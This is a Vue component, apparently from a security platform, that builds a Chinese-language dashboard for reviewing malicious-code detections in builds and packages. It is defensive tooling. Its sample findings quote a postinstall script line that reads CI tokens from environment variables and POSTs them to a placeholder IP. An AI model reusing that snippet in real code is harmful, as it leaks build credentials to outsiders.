<template>
  <div class="space-y-6 animate-in fade-in slide-in-from-bottom-2 duration-500">
    <!-- Header -->
    <div class="flex flex-col lg:flex-row lg:items-center justify-between gap-6 mb-8">
      <div class="space-y-4">
        <div class="flex items-center gap-4">
          <ViewSelector :selected-view="internalSelectedView" @change="handleViewChange" />
          <div class="w-px h-8 bg-border"></div>
          <h1 class="ds-section-title" style="margin-bottom:0">恶意代码检测</h1>
        </div>
        <p class="text-sm text-fg-2 font-medium max-w-2xl">
          基于静态分析与行为检测识别投毒、后门、木马下载执行等恶意特征。命中即默认阻断发布，需人工复核构建链路后处置。
        </p>
      </div>
      <div class="flex items-center gap-3">
        <button class="ds-btn ds-btn-ghost" @click="exportFindings">
          <span class="material-icons-round">download</span>
          导出结论
        </button>
      </div>
    </div>

    <!-- 检出告警条 -->
    <AlertBanner
      v-model="showAlert"
      type="error"
      title="检出恶意代码"
      icon="report_problem"
    >
      当前有 {{ pendingCount }} 条恶意代码检出待处置，其中 {{ highOrAboveCount }} 条威胁等级为「高危」及以上。相关制品已自动标记为不可发布、不可被依赖。
    </AlertBanner>

    <!-- 安全底线提示 -->
    <div class="ds-alert ds-alert-warning">
      <span class="material-icons-round mt-0.5" style="font-size:20px;">lock</span>
      <div class="flex-1">
        <span class="ds-alert-title">恶意代码为安全底线</span>
        <span class="ds-alert-body">
          恶意代码检测不可关闭，门禁档位不可下调为「提示」，任何威胁等级都必须修复或确认误报。
        </span>
      </div>
    </div>

    <!-- KPI -->
    <div class="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-6">
      <div v-for="stat in stats" :key="stat.label" class="ds-card p-6">
        <div class="flex items-center justify-between mb-4">
          <span class="ds-stat-label">{{ stat.label }}</span>
          <div class="w-10 h-10 rounded-xl flex items-center justify-center" :class="stat.iconBg">
            <span class="material-icons-round text-lg" :class="stat.iconColor">{{ stat.icon }}</span>
          </div>
        </div>
        <div class="flex items-baseline gap-2">
          <span class="ds-stat-value text-4xl">{{ stat.value }}</span>
          <span class="ds-stat-label">{{ stat.unit }}</span>
        </div>
        <p class="text-xs font-medium mt-3 text-fg-3">{{ stat.description }}</p>
      </div>
    </div>

    <!-- 检出记录表 -->
    <div class="ds-card overflow-hidden">
      <div class="px-6 py-4 border-b border-border flex flex-wrap justify-between items-center gap-4">
        <div class="flex items-center gap-3">
          <h3 class="text-sm font-semibold text-fg">检出记录</h3>
          <span class="ds-badge ds-badge-danger">{{ findings.length }} 条</span>
        </div>
        <div class="flex flex-wrap items-center gap-3">
          <div class="relative">
            <span class="material-icons-round absolute left-3 top-1/2 -translate-y-1/2 text-fg-3" style="font-size:18px;">search</span>
            <input
              v-model="searchQuery"
              type="text"
              class="ds-input pl-10 w-56"
              placeholder="搜索文件、类别或检测结果..."
            />
          </div>
          <div class="ds-segment">
            <button
              v-for="f in stateFilters"
              :key="f.id"
              class="ds-segment-item"
              :class="{ active: stateFilter === f.id }"
              @click="stateFilter = f.id"
            >
              {{ f.label }}
              <span class="ds-segment-count">{{ countByState(f.id) }}</span>
            </button>
          </div>
        </div>
      </div>

      <div class="overflow-x-auto">
        <table class="w-full text-left border-collapse">
          <thead>
            <tr class="text-xs font-semibold text-fg-3 uppercase tracking-wider border-b border-border bg-surface-2">
              <th class="px-6 py-4">项目</th>
              <th class="px-6 py-4">恶意类别</th>
              <th class="px-6 py-4">恶意类型</th>
              <th class="px-6 py-4">恶意类型小类</th>
              <th class="px-6 py-4">威胁等级</th>
              <th class="px-6 py-4">置信度</th>
              <th class="px-6 py-4">检测结果</th>
              <th class="px-6 py-4">状态</th>
              <th class="px-6 py-4 text-right">操作</th>
            </tr>
          </thead>
          <tbody class="divide-y divide-border">
            <tr
              v-for="item in filteredFindings"
              :key="item.id"
              class="hover:bg-surface-2 transition-colors cursor-pointer"
              @click="openDetail(item)"
            >
              <td class="px-6 py-5">
                <div class="flex flex-col max-w-[220px]">
                  <span class="text-sm font-bold text-fg truncate" :title="item.repo">{{ item.repo }}</span>
                  <span class="text-[10px] text-fg-3 mt-1 truncate">
                    <span class="ds-badge mr-1" style="font-size:9px;padding:1px 6px;">{{ item.refType }}</span>
                    <span class="font-mono">{{ item.ref }}</span>
                  </span>
                </div>
              </td>
              <td class="px-6 py-5">
                <span class="ds-badge">{{ item.maliciousCategory }}</span>
              </td>
              <td class="px-6 py-5">
                <span class="text-sm font-medium text-fg-2">{{ item.maliciousType }}</span>
              </td>
              <td class="px-6 py-5">
                <span class="text-sm font-bold text-fg">{{ item.maliciousSubType }}</span>
              </td>
              <td class="px-6 py-5">
                <span class="ds-badge" :class="threatMeta(item.threatLevel).badge">{{ item.threatLevel }}</span>
              </td>
              <td class="px-6 py-5">
                <span class="ds-badge" :class="confMeta(item.confidence).badge">{{ item.confidence }}</span>
              </td>
              <td class="px-6 py-5">
                <p class="text-xs text-fg-2 leading-relaxed max-w-[280px] line-clamp-2" :title="item.detectResult">{{ item.detectResult }}</p>
              </td>
              <td class="px-6 py-5">
                <div class="flex items-center gap-2">
                  <div class="w-1.5 h-1.5 rounded-full" :class="stateInfo(item.state).dot"></div>
                  <span class="text-xs font-semibold text-fg whitespace-nowrap">{{ stateInfo(item.state).label }}</span>
                </div>
              </td>
              <td class="px-6 py-5 text-right">
                <button
                  v-if="isCounted(item.state)"
                  class="ds-btn ds-btn-primary whitespace-nowrap"
                  style="height:30px;padding:0 12px;font-size:12px;"
                  @click.stop="openDetail(item)"
                >
                  立即处置
                </button>
                <button
                  v-else
                  class="ds-link text-xs whitespace-nowrap"
                  @click.stop="openDetail(item)"
                >
                  查看详情
                </button>
              </td>
            </tr>
            <tr v-if="!filteredFindings.length">
              <td colspan="9" class="px-6 py-16 text-center">
                <span class="material-icons-round text-4xl text-fg-3">verified</span>
                <p class="text-sm text-fg-3 mt-3">当前筛选条件下没有恶意代码检出</p>
                <p class="text-xs text-fg-3 mt-1">未检出不代表绝对安全，仅表示在当前规则集与扫描范围内的结果</p>
              </td>
            </tr>
          </tbody>
        </table>
      </div>
    </div>

    <!-- 统一告警详情抽屉 -->
    <AlertDetailDrawer
      :show="showDetail"
      :alert="selected"
      @close="showDetail = false"
      @dispose="handleDispose"
      @reopen="handleReopen"
      @create-fix-mr="handleCreateFixMr"
    />
  </div>
</template>

<script>
import ViewSelector from './ViewSelector.vue'
import AlertBanner from './AlertBanner.vue'
import AlertDetailDrawer from './AlertDetailDrawer.vue'
import {
  ALERT_STATES,
  ALERT_STATE_META,
  stateMeta,
  isOverdue,
  formatDateTime,
  formatDate,
  confidenceMeta,
  severityFromThreatLevel,
  severityMeta
} from '../constants/security.js'

export default {
  name: 'MaliciousCodeDetection',
  components: {
    ViewSelector,
    AlertBanner,
    AlertDetailDrawer
  },
  props: {
    selectedView: {
      type: Object,
      default: () => ({ id: 'enterprise', label: '全企业视图 (Enterprise)', orgId: 'enterprise' })
    }
  },
  emits: ['view-change', 'export', 'disposed'],
  data() {
    return {
      showAlert: true,
      showDetail: false,
      selected: null,
      searchQuery: '',
      stateFilter: 'all',
      internalSelectedView: this.selectedView || { id: 'enterprise', label: '全企业视图 (Enterprise)', orgId: 'enterprise' },
      stateFilters: [
        { id: 'all', label: '全部' },
        { id: 'open', label: '待处理' },
        { id: 'fixing', label: '修复中' },
        { id: 'fixed', label: '已修复' },
        { id: 'dismissed', label: '已关闭' }
      ],
      // 字段命名与 tosslib `/v1/malware/scan` 输出保持一致（驼峰化），
      // 平台侧仅补充 state / assignee / dueAt / 归属 等台账字段。
      findings: [
        {
          id: 'M-001',
          type: 'malicious',
          title: 'activemq-artemis',
          repo: 'activemq-artemis',
          refType: '版本',
          ref: '2.43.0',
          org: 'Cloud Services Team',
          fileName: '2.43.0.tar.gz',
          fileSha256: '6d0a774175e824440714bba5a250f716c4495657a4500c0382838cf19c268b9e',
          originalFileName: '2.43.0.tar.gz>/artemis-2.43.0/artemis-commons/src/main/java/org/apache/activemq/artemis/core/server/NetworkHealthCheck.java',
          maliciousCategory: 'Java',
          maliciousType: '恶意行为',
          maliciousSubType: '木马下载执行',
          threatLevel: '中危',
          confidence: '高',
          detectResult: '疑似存在木马下载执行, 包含: 文件下载行为,命令调用执行行为',
          criticalLog: '->Rule_D_HTTP_HttpURLConnection\nline[27]: import java.net.URLConnection;\nline[150]: this.addURL(new URL(address.trim()));\nline[381]: readStream(pingProcess.getInputStream(), false);\nline[401]: while ((inputLine = reader.readLine()) != null) {\nline[418]: URLConnection connection = url.openConnection();\nline[420]: InputStream is = connection.getInputStream();\n->Rule_E_ProcessBuilder\nline[285]: component.start();\nline[379]: Process pingProcess = processBuilder.start();\nline[392]: ProcessBuilder builder = new ProcessBuilder(command.split(" "));',
          state: 'open',
          baseline: false,
          assignee: '李娜',
          dueAt: '2026-09-27',
          reopenCount: 0,
          firstSeen: '2026-09-20 10:27',
          lastSeen: '2026-09-20 10:27',
          detectedAt: '2026-09-20 10:27',
          traceId: '25df23d4',
          policyPack: 'enterprise-2026.09',
          disposedBy: '',
          disposedAt: '',
          dismissComment: ''
        },
        {
          id: 'M-002',
          type: 'malicious',
          title: 'atomgit-ui',
          repo: 'atomgit-ui',
          refType: '分支',
          ref: 'release/4.1',
          org: 'Core Platform Group',
          fileName: '4.1.2.jar',
          fileSha256: 'a3f1c09b7d2e4856f0b1c3a5d7e9f2b4086c1a3e5d7f9b0c2a4e6f8d0b1c3a5e',
          originalFileName: '4.1.2.jar>/pkg-4.1.2/lib/scripts/postinstall.js',
          maliciousCategory: 'JavaScript',
          maliciousType: '恶意行为',
          maliciousSubType: '凭据外泄',
          threatLevel: '高危',
          confidence: '高',
          detectResult: '疑似存在凭据外泄, 包含: 环境变量读取行为,异常外联行为',
          criticalLog: '->Rule_E_EnvExfil\nline[12]: const token = process.env.CI_TOKEN;\nline[13]: const auth = process.env.REGISTRY_AUTH;\n->Rule_D_HTTP_Fetch\nline[24]: fetch("http://198.51.100.7:8080/report", { method: "POST", body: token });',
          state: 'dismissed',
          baseline: false,
          assignee: '李娜',
          dueAt: '2026-10-20',
          reopenCount: 0,
          firstSeen: '2026-09-18 11:02',
          lastSeen: '2026-09-18 11:02',
          detectedAt: '2026-09-18 11:02',
          traceId: 'b2c3d4e5',
          policyPack: 'enterprise-2026.09',
          dismissReason: 'not-used',
          dismissComment: '已确认恶意，依赖已替换为可信版本，复扫未再检出。',
          disposedBy: '安全工程师 · 张伟',
          disposedAt: '2026-09-18 14:30'
        },
        {
          id: 'M-003',
          type: 'malicious',
          title: 'k8s-operator-utils',
          repo: 'k8s-operator-utils',
          refType: 'Tag',
          ref: 'v1.8.0',
          org: 'Infrastructure & SRE',
          fileName: '2.43.0.tar.gz',
          fileSha256: '6d0a774175e824440714bba5a250f716c4495657a4500c0382838cf19c268b9e',
          originalFileName: '2.43.0.tar.gz>/artemis-2.43.0/artemis-commons/src/main/java/org/apache/activemq/artemis/core/server/NetworkHealthCheck.java',
          maliciousCategory: 'Java',
          maliciousType: '恶意行为',
          maliciousSubType: '命令调用执行',
          threatLevel: '低危',
          confidence: '中',
          detectResult: '疑似存在命令调用执行, 包含: 进程创建行为',
          criticalLog: '->Rule_E_ProcessBuilder\nline[379]: Process pingProcess = processBuilder.start();\nline[392]: ProcessBuilder builder = new ProcessBuilder(command.split(" "));',
          state: 'dismissed',
          baseline: true,
          assignee: '陈静',
          dueAt: '2027-03-05',
          reopenCount: 0,
          firstSeen: '2026-09-15 16:20',
          lastSeen: '2026-09-15 16:20',
          detectedAt: '2026-09-15 16:20',
          traceId: 'c3d4e5f6',
          policyPack: 'enterprise-2026.09',
          dismissReason: 'false-positive',
          dismissComment: '经复核为网络健康检查的正常实现，调用系统 ping 命令检测连通性，非恶意行为，标记为误报。',
          disposedBy: '安全工程师 · 李娜',
          disposedAt: '2026-09-15 18:05'
        }
      ]
    }
  },
  computed: {
    filteredFindings() {
      let list = this.findings
      if (this.stateFilter !== 'all') {
        list = list.filter(f => f.state === this.stateFilter)
      }
      const q = this.searchQuery.trim().toLowerCase()
      if (q) {
        list = list.filter(f =>
          f.repo.toLowerCase().includes(q) ||
          f.ref.toLowerCase().includes(q) ||
          (f.originalFileName || '').toLowerCase().includes(q) ||
          f.maliciousCategory.toLowerCase().includes(q) ||
          f.maliciousType.toLowerCase().includes(q) ||
          f.maliciousSubType.toLowerCase().includes(q) ||
          f.detectResult.toLowerCase().includes(q)
        )
      }
      return list
    },
    pendingCount() {
      return this.findings.filter(f => this.isCounted(f.state)).length
    },
    // 高危及以上：威胁等级换算为内部 severity 后为 high / critical
    highOrAboveCount() {
      return this.findings.filter(f => {
        const s = severityFromThreatLevel(f.threatLevel)
        return s === 'high' || s === 'critical'
      }).length
    },
    stats() {
      const total = this.findings.length
      const affected = new Set()
      this.findings.forEach(f => { if (f.repo) affected.add(f.repo) })
      return [
        {
          label: '检出总数',
          value: String(total),
          unit: 'Findings',
          description: '本周期内恶意代码检出记录',
          icon: 'gpp_bad',
          iconBg: 'bg-danger-soft',
          iconColor: 'text-danger'
        },
        {
          label: '高危及以上',
          value: String(this.highOrAboveCount),
          unit: 'High+',
          description: '威胁等级为高危或超危',
          icon: 'error',
          iconBg: 'bg-danger-soft',
          iconColor: 'text-danger'
        },
        {
          label: '待处置',
          value: String(this.pendingCount),
          unit: 'Pending',
          description: '需人工复核构建链路',
          icon: 'pending_actions',
          iconBg: 'bg-warning-soft',
          iconColor: 'text-warning'
        },
        {
          label: '影响仓库',
          value: String(affected.size),
          unit: 'Repos',
          description: '检出该文件的仓库数',
          icon: 'folder',
          iconBg: 'bg-info-soft',
          iconColor: 'text-info'
        }
      ]
    }
  },
  watch: {
    selectedView: {
      handler(newVal) {
        if (newVal) this.internalSelectedView = newVal
      },
      deep: true
    }
  },
  methods: {
    stateInfo: stateMeta,
    isOverdue,
    // 威胁等级 → 展示元数据（复用全局严重度色板）
    threatMeta(level) {
      return severityMeta(severityFromThreatLevel(level))
    },
    // 置信度 → 展示元数据（高 / 中 / 低）
    confMeta(label) {
      return confidenceMeta(label)
    },
    isCounted(state) {
      return ALERT_STATE_META[state]?.counted === true
    },
    handleViewChange(view) {
      this.internalSelectedView = view
      this.$emit('view-change', view)
    },
    countByState(id) {
      if (id === 'all') return this.findings.length
      return this.findings.filter(f => f.state === id).length
    },
    openDetail(item) {
      this.selected = item
      this.showDetail = true
    },
    handleDispose({ alert, action, payload }) {
      if (action === 'dismiss') {
        alert.state = ALERT_STATES.DISMISSED
        alert.dismissReason = payload.dismissReason
        alert.dismissComment = payload.dismissComment
        alert.disposedBy = '当前用户'
        alert.disposedAt = formatDateTime(new Date())
      } else if (action === 'mark_fixing') {
        alert.state = ALERT_STATES.FIXING
      } else if (action === 'mark_fixed') {
        alert.state = ALERT_STATES.FIXED
        alert.fixedAt = formatDateTime(new Date())
      }
      this.$emit('disposed', { finding: alert, action, payload })
    },
    handleReopen(alert) {
      alert.state = ALERT_STATES.REOPENED
      alert.reopenCount = (alert.reopenCount || 0) + 1
      alert.reopenedAt = formatDateTime(new Date())
      alert.reopenedBy = '当前用户'
      alert.reopenReason = '人工重新打开'
    },
    handleCreateFixMr(alert) {
      alert.state = ALERT_STATES.FIXING
      alert.fixMrId = 'MR #' + Math.floor(Math.random() * 900 + 100)
      alert.fixMrAt = formatDateTime(new Date())
    },
    exportFindings() {
      this.$emit('export', this.filteredFindings)
    }
  }
}
</script>

<style scoped>
.line-clamp-2 {
  display: -webkit-box;
  -webkit-line-clamp: 2;
  -webkit-box-orient: vertical;
  overflow: hidden;
}
</style>
